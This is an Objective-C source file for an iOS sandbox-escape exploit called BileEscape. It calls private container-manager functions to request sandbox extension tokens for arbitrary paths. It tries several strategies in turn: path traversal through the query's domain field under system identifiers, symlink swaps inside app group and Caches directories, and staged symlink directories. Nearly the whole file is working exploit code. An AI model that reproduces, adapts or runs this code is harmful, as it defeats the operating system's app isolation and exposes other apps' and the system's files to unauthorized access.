// BileEscape — see BileEscape.h. MIT portions (c) KAMUI project / sasobhabha
// Gester; core primitive informed by forcequitOS bad_query / worse_query
// research (GPL-3.0). Bile adaptation: logging via NSLog, group resolution
// falls back to the bundle group id, strategies return raw handles.
#import "BileEscape.h"
#import <dlfcn.h>
#import <CoreFoundation/CoreFoundation.h>
#import <sys/stat.h>
#import <sys/mount.h>
#import <sys/fsgetpath.h>
#import <dirent.h>
#import <fcntl.h>
#import <unistd.h>
#import <errno.h>
#import <string.h>
#import <stdlib.h>

NSString * const BileEscapeErrorDomain = @"BileEscapeErrorDomain";

static NSString *gGroupID;
static NSArray<NSString *> *gGroupIDs;
static NSString *gEscapeGroupRoot;
static int gTraversalState;
static BOOL gClass2ParentEnabled;

BOOL BileClass2ParentEnabled(void) { return gClass2ParentEnabled; }

void BileSetClass2ParentEnabled(BOOL on) {
    gClass2ParentEnabled = on;
    [[NSUserDefaults standardUserDefaults] setBool:on forKey:@"BileClass2ParentEnabled"];
    [[NSUserDefaults standardUserDefaults] synchronize];
    NSLog(@"[BileEscape] class2-parent enabled=%d", on);
}

static void BElog(NSString *fmt, ...) {
    va_list ap;
    va_start(ap, fmt);
    NSString *s = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    NSLog(@"[BileEscape] %@", s);
}

NSString *BileEscapeGroupID(void) {
    if (gGroupID) return gGroupID;
    // Dynamic group from own SecTask (KAMUI approach).
    void *sec = dlopen("/System/Library/Frameworks/Security.framework/Security", RTLD_NOW);
    typedef CFTypeRef (*create_fn)(CFAllocatorRef);
    typedef CFTypeRef (*copy_ent_fn)(CFTypeRef, CFStringRef, CFErrorRef *);
    create_fn create = (create_fn)dlsym(RTLD_DEFAULT, "SecTaskCreateFromSelf");
    if (!create && sec) create = (create_fn)dlsym(sec, "SecTaskCreateFromSelf");
    copy_ent_fn copy = (copy_ent_fn)dlsym(RTLD_DEFAULT, "SecTaskCopyValueForEntitlement");
    if (!copy && sec) copy = (copy_ent_fn)dlsym(sec, "SecTaskCopyValueForEntitlement");
    if (create && copy) {
        CFTypeRef task = create(kCFAllocatorDefault);
        if (task) {
            CFTypeRef val = copy(task, CFSTR("com.apple.security.application-groups"), NULL);
            if (val) {
                if (CFGetTypeID(val) == CFArrayGetTypeID()) {
                    CFArrayRef arr = (CFArrayRef)val;
                    NSMutableArray *all = [NSMutableArray array];
                    for (CFIndex i = 0; i < CFArrayGetCount(arr); i++) {
                        CFTypeRef x = CFArrayGetValueAtIndex(arr, i);
                        if (x && CFGetTypeID(x) == CFStringGetTypeID()) {
                            [all addObject:[(__bridge NSString *)x copy]];
                        }
                    }
                    if (all.count) { gGroupIDs = [all copy]; gGroupID = all.firstObject; }
                } else if (CFGetTypeID(val) == CFStringGetTypeID()) {
                    NSString *s = [(__bridge NSString *)val copy];
                    if (s.length) { gGroupIDs = @[s]; gGroupID = s; }
                }
                CFRelease(val);
            }
            CFRelease(task);
        }
    }
    if (!gGroupID) {
        NSString *bundle = [[NSBundle mainBundle] bundleIdentifier];
        NSString *def = [NSString stringWithFormat:@"group.%@", bundle ?: @"x"];
        if ([[NSFileManager defaultManager] containerURLForSecurityApplicationGroupIdentifier:def]) {
            gGroupID = def; gGroupIDs = @[def];
        } else if ([[NSFileManager defaultManager] containerURLForSecurityApplicationGroupIdentifier:@"group.com.d3vin4.bile"]) {
            gGroupID = @"group.com.d3vin4.bile"; gGroupIDs = @[@"group.com.d3vin4.bile"];
        }
    }
    BElog(@"app group entitlement: %@", gGroupID ?: @"(none)");
    return gGroupID;
}

NSArray<NSString *> *BileEscapeGroupIDs(void) {
    BileEscapeGroupID();
    return gGroupIDs ?: @[];
}

// ---- MCM API ---------------------------------------------------------------
#if __has_include(<xpc/xpc.h>)
#import <xpc/xpc.h>
#else
typedef void *xpc_object_t;
#endif
typedef xpc_object_t (*xpc_string_create_fn)(const char *);
typedef xpc_object_t (*xpc_release_fn)(xpc_object_t);
typedef void *(*fn_create)(void);
typedef void (*fn_set_u64)(void *, uint64_t);
typedef void (*fn_set_obj)(void *, xpc_object_t);
typedef void (*fn_set_cstr)(void *, const char *);
typedef void *(*fn_get_one)(void *);
typedef char *(*fn_copy_str)(void *);
typedef const char *(*fn_get_path)(void *);
typedef void (*fn_free)(void *);
typedef int64_t (*fn_consume)(const char *);
typedef int64_t (*fn_release)(int64_t);
typedef void *(*fn_err)(void *);
typedef const char *(*fn_err_msg)(void *);
typedef int (*fn_err_int)(void *);

typedef struct {
    void *h;
    fn_create create;
    fn_set_u64 set_class;
    fn_set_obj set_ids;
    fn_set_obj set_group_ids;
    fn_set_u64 set_flags;
    fn_set_u64 set_part;
    fn_set_cstr set_domain;
    fn_get_one get_one;
    fn_copy_str copy_token;
    fn_get_path get_path;
    fn_free query_free;
    fn_consume consume;
    fn_release release;
    fn_err last_error;
    fn_err_msg err_message;
    fn_err_int err_posix;
} mcm_t;

static mcm_t gMCM;
static xpc_string_create_fn p_xpc_string_create;
static xpc_release_fn p_xpc_release;

static void *be_sym(void *h, const char *a, const char *b) {
    void *p = dlsym(h, a);
    if (!p && b) p = dlsym(h, b);
    return p;
}

static void be_load_mcm(void) {
    if (gMCM.create) return;
    memset(&gMCM, 0, sizeof(gMCM));
    gMCM.h = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL);
    if (!gMCM.h) { BElog(@"dlopen MCM failed: %s", dlerror()); return; }
    gMCM.create = (fn_create)be_sym(gMCM.h, "container_query_create", NULL);
    gMCM.set_class = (fn_set_u64)be_sym(gMCM.h, "container_query_set_class", NULL);
    gMCM.set_ids = (fn_set_obj)be_sym(gMCM.h, "container_query_set_identifiers", NULL);
    gMCM.set_group_ids = (fn_set_obj)be_sym(gMCM.h, "container_query_set_group_identifiers", NULL);
    gMCM.set_flags = (fn_set_u64)be_sym(gMCM.h, "container_query_operation_set_flags", "container_query_set_flags");
    gMCM.set_part = (fn_set_u64)be_sym(gMCM.h, "container_query_operation_set_part", "container_query_set_part");
    gMCM.set_domain = (fn_set_cstr)be_sym(gMCM.h, "container_query_operation_set_part_domain", "container_query_set_part_domain");
    gMCM.get_one = (fn_get_one)be_sym(gMCM.h, "container_query_get_single_result", NULL);
    gMCM.copy_token = (fn_copy_str)be_sym(gMCM.h, "container_copy_sandbox_token", NULL);
    gMCM.get_path = (fn_get_path)be_sym(gMCM.h, "container_object_get_path", NULL);
    gMCM.query_free = (fn_free)be_sym(gMCM.h, "container_query_free", NULL);
    gMCM.consume = (fn_consume)dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
    gMCM.release = (fn_release)dlsym(RTLD_DEFAULT, "sandbox_extension_release");
    p_xpc_string_create = (xpc_string_create_fn)dlsym(RTLD_DEFAULT, "xpc_string_create");
    p_xpc_release = (xpc_release_fn)dlsym(RTLD_DEFAULT, "xpc_release");
    BElog(@"MCM loaded=%d", gMCM.h != NULL);
}

static void be_log_query_error(void *q, NSString *where) {
    if (!q || !gMCM.last_error) return;
    void *e = gMCM.last_error(q);
    if (!e) return;
    int posix = gMCM.err_posix ? gMCM.err_posix(e) : 0;
    const char *msg = gMCM.err_message ? gMCM.err_message(e) : NULL;
    BElog(@"%@: last_error posix=%d msg=%s", where, posix, msg ? msg : "(null)");
}

static void be_recover(NSString *path, NSString *bak) {
    NSFileManager *fm = [NSFileManager defaultManager];
    if (![fm fileExistsAtPath:bak]) return;
    [fm removeItemAtPath:path error:nil];
    NSError *e = nil;
    if (![fm moveItemAtPath:bak toPath:path error:&e]) {
        BElog(@"recover %@ -> %@ failed: %@", bak, path, e);
    }
}

static BOOL be_swap_path(NSString *path, NSString *target, NSString *bak) {
    NSFileManager *fm = [NSFileManager defaultManager];
    [fm removeItemAtPath:bak error:nil];
    if ([fm fileExistsAtPath:path]) {
        NSError *e = nil;
        if (![fm moveItemAtPath:path toPath:bak error:&e]) {
            BElog(@"swap move %@ -> %@ failed: %@", path, bak, e);
            return NO;
        }
    }
    unlink(path.fileSystemRepresentation);
    errno = 0;
    int r = symlink(target.fileSystemRepresentation, path.fileSystemRepresentation);
    if (r != 0) {
        BElog(@"symlink %@ -> %@ failed errno=%d (%s)", path, target, errno, strerror(errno));
        if ([fm fileExistsAtPath:bak]) [fm moveItemAtPath:bak toPath:path error:nil];
        return NO;
    }
    return YES;
}

static void be_restore_path(NSString *path, NSString *bak) {
    NSFileManager *fm = [NSFileManager defaultManager];
    if ([fm fileExistsAtPath:bak]) {
        [fm removeItemAtPath:path error:nil];
        NSError *e = nil;
        if (![fm moveItemAtPath:bak toPath:path error:&e]) {
            BElog(@"restore %@ -> %@ failed: %@", bak, path, e);
        }
    } else {
        if ([fm fileExistsAtPath:path]) {
            struct stat st;
            if (lstat(path.fileSystemRepresentation, &st) == 0 && S_ISLNK(st.st_mode)) {
                [fm removeItemAtPath:path error:nil];
            }
        }
        if (![fm fileExistsAtPath:path]) {
            [fm createDirectoryAtPath:path withIntermediateDirectories:YES attributes:nil error:nil];
        }
    }
}

static NSString *be_dots(int n) {
    NSMutableArray *a = [NSMutableArray array];
    for (int i = 0; i < n; i++) [a addObject:@".."];
    return [a componentsJoinedByString:@"/"];
}

static int64_t be_query_escape(uint64_t cls, NSString *ident, BOOL group,
                               uint64_t part, NSString *domain, uint64_t flags,
                               NSString *label, NSString **outPath) {
    if (!gMCM.create || !ident.length) return -1;
    void *q = gMCM.create();
    if (!q) return -2;
    gMCM.set_class(q, cls);
    xpc_object_t x = p_xpc_string_create ? p_xpc_string_create(ident.UTF8String) : NULL;
    if (group && gMCM.set_group_ids) gMCM.set_group_ids(q, x);
    else if (gMCM.set_ids) gMCM.set_ids(q, x);
    else if (gMCM.set_group_ids) gMCM.set_group_ids(q, x);
    if (gMCM.set_part) gMCM.set_part(q, part);
    if (domain.length && gMCM.set_domain) gMCM.set_domain(q, domain.UTF8String);
    if (gMCM.set_flags) gMCM.set_flags(q, flags);
    if (x && p_xpc_release) p_xpc_release(x);

    void *res = gMCM.get_one(q);
    NSString *path = nil;
    if (res && gMCM.get_path) {
        const char *cp = gMCM.get_path(res);
        if (cp) path = [NSString stringWithUTF8String:cp];
    }
    char *tok = (res && gMCM.copy_token) ? gMCM.copy_token(res) : NULL;
    int64_t h = (tok && gMCM.consume) ? gMCM.consume(tok) : -5;
    BElog(@"strategy %@: cls=%llu ident=%@ part=%llu result=%p path=%@ token=%s consume=%lld",
          label, cls, ident, part, res, path ?: @"(null)", tok ? "YES" : "NO", (long long)h);
    if (!res) be_log_query_error(q, label);
    if (tok) free(tok);
    gMCM.query_free(q);
    if (h >= 0 && outPath) *outPath = path;
    return h;
}

static int64_t be_escape_class2_subpath(NSString *target, NSString **linkOut) {
    NSString *home = NSHomeDirectory();
    NSString *bid = [[NSBundle mainBundle] bundleIdentifier];
    if (!home.length || !bid.length) return -6;
    if (!gMCM.set_domain) return -1;
    NSFileManager *fm = [NSFileManager defaultManager];
    NSString *caches = [[home stringByAppendingPathComponent:@"Library"] stringByAppendingPathComponent:@"Caches"];
    [fm createDirectoryAtPath:caches withIntermediateDirectories:YES attributes:nil error:nil];
    NSString *leaf = [NSString stringWithFormat:@".bq_link_%d", getpid()];
    NSString *link = [caches stringByAppendingPathComponent:leaf];
    unlink(link.fileSystemRepresentation);
    if (symlink(target.fileSystemRepresentation, link.fileSystemRepresentation) != 0) {
        BElog(@"class2-subpath: symlink failed errno=%d (%s)", errno, strerror(errno));
        return -2;
    }
    NSArray *domains = @[leaf, [@"Caches/" stringByAppendingString:leaf], [@"Library/Caches/" stringByAppendingString:leaf]];
    int64_t last = -1;
    for (NSString *domain in domains) {
        NSString *path = nil;
        int64_t h = be_query_escape(2, bid, NO, 3, domain, 0x8100000000ULL,
                                    [@"class2-subpath-" stringByAppendingString:domain], &path);
        if (h >= 0) {
            DIR *d = opendir(target.fileSystemRepresentation);
            if (!d) {
                BElog(@"class2-subpath: token did not open target (%@)", path ?: @"(null)");
                if (gMCM.release) gMCM.release(h);
                last = -5; continue;
            }
            closedir(d);
            unlink(link.fileSystemRepresentation);
            if (linkOut) *linkOut = target;
            BElog(@"escape: using class2 subpath (%@)", domain);
            return h;
        }
        last = h;
    }
    unlink(link.fileSystemRepresentation);
    return last;
}

static int64_t be_escape_class2_stage(NSString *target, NSString **linkOut) {
    NSString *home = NSHomeDirectory();
    NSString *bid = [[NSBundle mainBundle] bundleIdentifier];
    if (!home.length || !bid.length || !gMCM.set_domain) return -6;
    NSFileManager *fm = [NSFileManager defaultManager];
    NSString *caches = [[home stringByAppendingPathComponent:@"Library"] stringByAppendingPathComponent:@"Caches"];
    [fm createDirectoryAtPath:caches withIntermediateDirectories:YES attributes:nil error:nil];
    NSString *tag = [NSString stringWithFormat:@".bq_stage_%d", getpid()];
    NSString *stage = [caches stringByAppendingPathComponent:tag];
    NSString *link = [caches stringByAppendingPathComponent:[NSString stringWithFormat:@".bq_slink_%d", getpid()]];
    NSString *stageLib = [stage stringByAppendingPathComponent:@"Library"];
    NSString *stageCaches = [stageLib stringByAppendingPathComponent:@"Caches"];
    [fm removeItemAtPath:stage error:nil];
    unlink(link.fileSystemRepresentation);
    if (![fm createDirectoryAtPath:stageLib withIntermediateDirectories:YES attributes:nil error:nil]) return -2;
    if (symlink(target.fileSystemRepresentation, stageCaches.fileSystemRepresentation) != 0) { [fm removeItemAtPath:stage error:nil]; return -2; }
    if (symlink(stage.fileSystemRepresentation, link.fileSystemRepresentation) != 0) { unlink(stageCaches.fileSystemRepresentation); [fm removeItemAtPath:stage error:nil]; return -2; }
    NSArray *domains = @[[@"Library/Caches/" stringByAppendingString:link.lastPathComponent],
                         [@"Caches/" stringByAppendingString:link.lastPathComponent],
                         link.lastPathComponent];
    int64_t last = -1;
    for (NSString *domain in domains) {
        NSString *path = nil;
        int64_t h = be_query_escape(2, bid, NO, 3, domain, 0x8100000000ULL,
                                    [@"class2-stage-" stringByAppendingString:domain], &path);
        if (h >= 0) {
            DIR *d = opendir(target.fileSystemRepresentation);
            if (!d) { BElog(@"class2-stage: token did not open target"); if (gMCM.release) gMCM.release(h); last = -5; continue; }
            closedir(d);
            unlink(link.fileSystemRepresentation);
            unlink(stageCaches.fileSystemRepresentation);
            rmdir(stageLib.fileSystemRepresentation);
            rmdir(stage.fileSystemRepresentation);
            if (linkOut) *linkOut = target;
            BElog(@"escape: using class2 stage (%@)", domain);
            return h;
        }
        last = h;
    }
    unlink(link.fileSystemRepresentation);
    unlink(stageCaches.fileSystemRepresentation);
    rmdir(stageLib.fileSystemRepresentation);
    rmdir(stage.fileSystemRepresentation);
    return last;
}

static int64_t be_escape_class2_parent(NSString *target, NSString **linkOut) {
    NSString *home = NSHomeDirectory();
    NSString *bid = [[NSBundle mainBundle] bundleIdentifier];
    if (!home.length || !bid.length) return -6;
    NSFileManager *fm = [NSFileManager defaultManager];
    NSString *lib = [home stringByAppendingPathComponent:@"Library"];
    NSString *bak = [home stringByAppendingPathComponent:@"Library.bole"];
    NSString *caches = [lib stringByAppendingPathComponent:@"Caches"];
    if ([fm fileExistsAtPath:bak]) {
        struct stat st;
        BOOL temp = ([fm fileExistsAtPath:lib] && lstat(caches.fileSystemRepresentation, &st) == 0 && S_ISLNK(st.st_mode));
        if (temp || ![fm fileExistsAtPath:lib]) be_restore_path(lib, bak);
        else { BElog(@"class2-parent: stale bak exists; refusing"); return -2; }
    }
    if (![fm fileExistsAtPath:lib]) return -2;
    NSError *e = nil;
    if (![fm moveItemAtPath:lib toPath:bak error:&e]) { BElog(@"class2-parent: move Library -> bak failed: %@", e); return -2; }
    if (![fm createDirectoryAtPath:lib withIntermediateDirectories:YES attributes:nil error:&e]) { [fm moveItemAtPath:bak toPath:lib error:nil]; return -2; }
    if (symlink(target.fileSystemRepresentation, caches.fileSystemRepresentation) != 0) { BElog(@"class2-parent: symlink Caches failed errno=%d", errno); be_restore_path(lib, bak); return -2; }
    NSString *path = nil;
    int64_t h = be_query_escape(2, bid, NO, 3, @"", 0x8100000000ULL, @"class2-parent", &path);
    unlink(caches.fileSystemRepresentation);
    rmdir(lib.fileSystemRepresentation);
    NSError *re = nil;
    if (![fm moveItemAtPath:bak toPath:lib error:&re]) { BElog(@"class2-parent: restore Library failed: %@", re); be_restore_path(lib, bak); }
    if (h >= 0) {
        DIR *d = opendir(target.fileSystemRepresentation);
        if (!d) { if (gMCM.release) gMCM.release(h); return -5; }
        closedir(d);
        if (linkOut) *linkOut = target;
        BElog(@"escape: using class2 parent -> %@", target);
        return h;
    }
    return h;
}

static int64_t be_escape_symlink(NSString *target, NSString **linkOut) {
    NSArray<NSString *> *ids = BileEscapeGroupIDs();
    if (!ids.count) return -6;
    NSFileManager *fm = [NSFileManager defaultManager];
    int64_t last = -6;
    for (NSString *gid in ids) {
        NSURL *u = [fm containerURLForSecurityApplicationGroupIdentifier:gid];
        NSString *groot = u.path;
        if (!groot.length) continue;
        NSString *lib = [groot stringByAppendingPathComponent:@"Library"];
        NSString *caches = [lib stringByAppendingPathComponent:@"Caches"];
        NSString *bak = [lib stringByAppendingPathComponent:@"Caches.bole"];
        [fm createDirectoryAtPath:lib withIntermediateDirectories:YES attributes:nil error:nil];
        be_recover(caches, bak);
        if (![fm fileExistsAtPath:caches]) [fm createDirectoryAtPath:caches withIntermediateDirectories:YES attributes:nil error:nil];
        if (!be_swap_path(caches, target, bak)) { be_restore_path(caches, bak); last = -2; continue; }
        NSString *path = nil;
        // Public worse_query-compatible class7/part3 flags; no 3105 beta binary code copied.
        int64_t h = be_query_escape(7, gid, YES, 3, @"", 0x0000008000000000ULL, @"kernal-public-worse-query", &path);
        if (h < 0) h = be_query_escape(7, gid, YES, 3, @"", 0x8100000000ULL, [@"class7-symlink/" stringByAppendingString:gid], &path);
        if (h >= 0) { gEscapeGroupRoot = groot; if (linkOut) *linkOut = caches; return h; }
        be_restore_path(caches, bak);
        last = h;
    }
    return last;
}

int64_t BileEscape(NSString *target) {
    NSString *bid = [[NSBundle mainBundle] bundleIdentifier];
    static dispatch_once_t once;
    static BOOL loaded = NO;
    dispatch_once(&once, ^{
        // Default ON (nil = never chosen → enabled). Only an explicit NO
        // in UserDefaults turns it off; the crash-guard below also flips it
        // back to NO if a previous attempt never finished.
        id seen = [[NSUserDefaults standardUserDefaults] objectForKey:@"BileClass2ParentEnabled"];
        gClass2ParentEnabled = NO; // KERNAL private candidate: parent relocation disabled.
        if (gClass2ParentEnabled && [[NSUserDefaults standardUserDefaults] boolForKey:@"BileClass2ParentCrashGuard"]) {
            gClass2ParentEnabled = NO;
            [[NSUserDefaults standardUserDefaults] setBool:NO forKey:@"BileClass2ParentEnabled"];
            [[NSUserDefaults standardUserDefaults] setBool:NO forKey:@"BileClass2ParentCrashGuard"];
            [[NSUserDefaults standardUserDefaults] synchronize];
            BElog(@"class2-parent disabled after a previous attempt did not finish");
        } else if (gClass2ParentEnabled) {
            [[NSUserDefaults standardUserDefaults] setBool:YES forKey:@"BileClass2ParentCrashGuard"];
            [[NSUserDefaults standardUserDefaults] synchronize];
        }
    });
    (void)loaded;
    if (!target.length) return -1;
    be_load_mcm();
    int64_t last = -1;
    NSString *p = nil;
    NSString *link = nil;

    // 1. class13 traversal (no group)
    if (gTraversalState >= 0 && target.isAbsolutePath) {
        NSString *dom = [be_dots(12) stringByAppendingString:target];
        int64_t h = be_query_escape(13, @"systemgroup.com.apple.mobilegestaltcache", YES, 3, dom, 0x8100000000ULL, @"class13-traversal", &p);
        if (h >= 0) { gTraversalState = 1; BElog(@"escape: using class13 traversal"); return h; }
        gTraversalState = -1; last = h;
    }
    // 2. class7 symlink (dynamic group)
    NSString *gid = BileEscapeGroupID();
    if (gid.length) {
        int64_t h = be_escape_symlink(target, &link);
        if (h >= 0) { BElog(@"escape: using class7 symlink (%@)", gid); return h; }
        last = h;
    }
    // 3. class2 stage (safe, no group)
    { int64_t h = be_escape_class2_stage(target, &link); if (h >= 0) { BElog(@"escape: using class2 stage"); return h; } last = h; }
    // 4. class2 subpath (safe, no group)
    { int64_t h = be_escape_class2_subpath(target, &link); if (h >= 0) { BElog(@"escape: using class2 subpath"); return h; } last = h; }
    // 5. class2 parent (opt-in)
    if (NO) { // Explicitly excluded in KERNAL private candidate.
        int64_t h = be_escape_class2_parent(target, &link);
        [[NSUserDefaults standardUserDefaults] setBool:NO forKey:@"BileClass2ParentCrashGuard"];
        [[NSUserDefaults standardUserDefaults] synchronize];
        if (h >= 0) { BElog(@"escape: using class2 parent"); return h; }
        last = h;
    } else {
        BElog(@"class2-parent disabled (enable in Logs tab if no app group)");
    }
    // 6. class12 geod traversal (no group)
    if (target.isAbsolutePath) {
        NSString *dom = [be_dots(12) stringByAppendingString:target];
        int64_t h = be_query_escape(12, @"com.apple.geod", NO, 3, dom, 0x8100000000ULL, @"class12-geod-traversal", &p);
        if (h >= 0) { BElog(@"escape: using class12 geod traversal"); return h; }
        last = h;
    }
    (void)bid;
    BElog(@"escape: all strategies failed (last=%lld) target=%@", (long long)last, target);
    return last;
}

void BileEndEscape(int64_t handle) {
    if (handle >= 0 && gMCM.release) gMCM.release(handle);
    NSString *groot = gEscapeGroupRoot;
    gEscapeGroupRoot = nil;
    if (!groot.length) return;
    NSString *lib = [groot stringByAppendingPathComponent:@"Library"];
    NSString *caches = [lib stringByAppendingPathComponent:@"Caches"];
    NSString *bak = [lib stringByAppendingPathComponent:@"Caches.bole"];
    be_restore_path(caches, bak);
}
